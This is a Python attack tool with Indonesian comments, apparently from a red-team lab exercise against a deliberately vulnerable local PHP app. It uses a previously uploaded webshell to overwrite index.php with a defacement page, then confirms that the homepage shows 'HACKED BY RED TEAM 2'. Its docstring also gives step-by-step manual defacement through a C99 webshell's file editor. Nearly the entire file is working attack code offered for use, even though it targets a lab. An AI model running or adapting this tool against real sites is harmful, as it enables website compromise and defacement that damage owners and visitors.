#!/usr/bin/env python3
"""
╔══════════════════════════════════════════╗
║  TOOL #3: DEFACE EXECUTOR               ║
║  Dibuat oleh: Red Team 2 — PoC Developer      ║
║  Dibuat oleh: Red Team 2 (Defacing Specialist) ║
╚══════════════════════════════════════════╝

Fungsi:
  Ini tool BANTU (fallback otomatis) pakai webshell.php sederhana.

  ⚠️ CARA UTAMA = MANUAL lewat browser pakai C99 SHELL (c99.php)!
  Karena C99 shell punya file manager lengkap, Team Lead yang megang kendali
  penuh untuk menebas index.php.

Cara Manual (ALI) pakai C99 Shell:
  1. Buka browser → akses /uploads/c99.php (dari webshell_url.txt)
  2. C99 shell muncul: file manager + command line + banyak fitur
  3. Navigasi ke parent dir (klik "..") sampai ke folder root v1-vulnerable
  4. Klik index.php → pilih "Edit" (icon change/pencil)
  5. Textarea editor muncul berisi isi asli index.php
  6. Buka deface_page.html → copy semua → paste gantikan isi
  7. Klik "Save" → kembali ke homepage → DEFACED! 🔥💀

Usage (via terminal — fallback, pakai webshell.php):
  python3 deface.py http://127.0.0.1:8000
  python3 deface.py http://127.0.0.1:8000 --target-file dashboard.php
"""

import os
import sys
import requests
from urllib.parse import urljoin


BANNER = """
  ┌─────────────────────────────────────┐
  │  💀 DEFACE EXECUTOR — Red Team 2   │
  │  Target: Overwrite index.php        │
  └─────────────────────────────────────┘
"""

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DEFACE_PATH = os.path.join(BASE_DIR, "deface_page.html")


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 deface.py <TARGET_URL> [--target-file FILE]")
        print("Contoh: python3 deface.py http://127.0.0.1:8000")
        print("        python3 deface.py http://127.0.0.1:8000 --target-file dashboard.php")
        print()
        print("💡 TIPS: Cara lebih keren — lakukan MANUAL lewat browser!")
        print("    Buka webshell di browser, edit index.php, paste deface lu sendiri.")
        sys.exit(1)

    base_url = sys.argv[1].rstrip("/")
    target_file = "../index.php"

    if "--target-file" in sys.argv:
        idx = sys.argv.index("--target-file")
        if idx + 1 < len(sys.argv):
            target_file = "../" + sys.argv[idx + 1]

    # Baca URL webshell
    webshell_url_file = os.path.join(BASE_DIR, "webshell_url.txt")
    if not os.path.exists(webshell_url_file):
        print(f"[-] File webshell_url.txt tidak ditemukan!")
        print(f"    Jalankan dulu: python3 upload_webshell.py {base_url}")
        print(f"    ATAU upload manual via Burp Suite / browser.")
        sys.exit(1)

    with open(webshell_url_file) as f:
        webshell_url = f.read().strip()

    if not webshell_url:
        print("[-] URL webshell kosong.")
        sys.exit(1)

    # Baca deface page
    if not os.path.exists(DEFACE_PATH):
        print(f"[-] File deface tidak ditemukan: {DEFACE_PATH}")
        sys.exit(1)

    with open(DEFACE_PATH, "r", encoding="utf-8") as fp:
        deface_content = fp.read()

    print(BANNER)
    print(f"[*] Target: {base_url}/")
    print(f"[*] Webshell: {webshell_url}")
    print(f"[*] File target: {target_file}")
    print(f"[*] Deface size: {len(deface_content)} bytes")
    print(f"[*] Deface dari: deface_page.html (Red Team 2)")
    print()

    # ================================================================
    # EKSEKUSI: Kirim perintah overwrite ke webshell
    # ================================================================
    print("[*] Mengirim perintah overwrite ke webshell...")

    overwrite_params = {
        "action": "overwrite",
        "file": target_file,
    }

    try:
        resp = requests.post(
            webshell_url,
            params=overwrite_params,
            data={"content": deface_content},
            timeout=15,
        )
    except requests.RequestException as e:
        print(f"[-] Gagal akses webshell: {e}")
        print(f"[!] Coba akses manual: {webshell_url}")
        sys.exit(1)

    print(f"[*] HTTP Status: {resp.status_code}")

    if "successfully" in resp.text.lower():
        print(f"[+] File berhasil ditimpa!\n")
    else:
        print(f"[*] Response: {resp.text[:300]}")
        print(f"[!] Mungkin gagal. Coba manual lewat browser.\n")

    # Verifikasi deface
    print("[*] Verifikasi halaman utama...")
    try:
        home_resp = requests.get(base_url, timeout=10)
    except requests.RequestException:
        print("[-] Gagal verifikasi.")
        sys.exit(1)

    if "HACKED BY RED TEAM 2" in home_resp.text.upper():
        print("\n" + "=" * 54)
        print("  🔥💀 DEFACEMENT BERHASIL! 💀🔥")
        print("  Halaman utama target sudah berubah!")
        print("  Karya: Red Team 2 — Defacing Specialist")
        print("=" * 54)
        print(f"\n  Buka browser: {base_url}")
        print(f"  Nikmati hasilnya. Good job, Red Team 2!\n")
    else:
        print("[-] Halaman utama belum berubah.")
        print(f"[!] Buka webshell manual: {webshell_url}")
        print(f"    Lalu edit ../index.php dan paste isi deface_page.html")


if __name__ == "__main__":
    main()
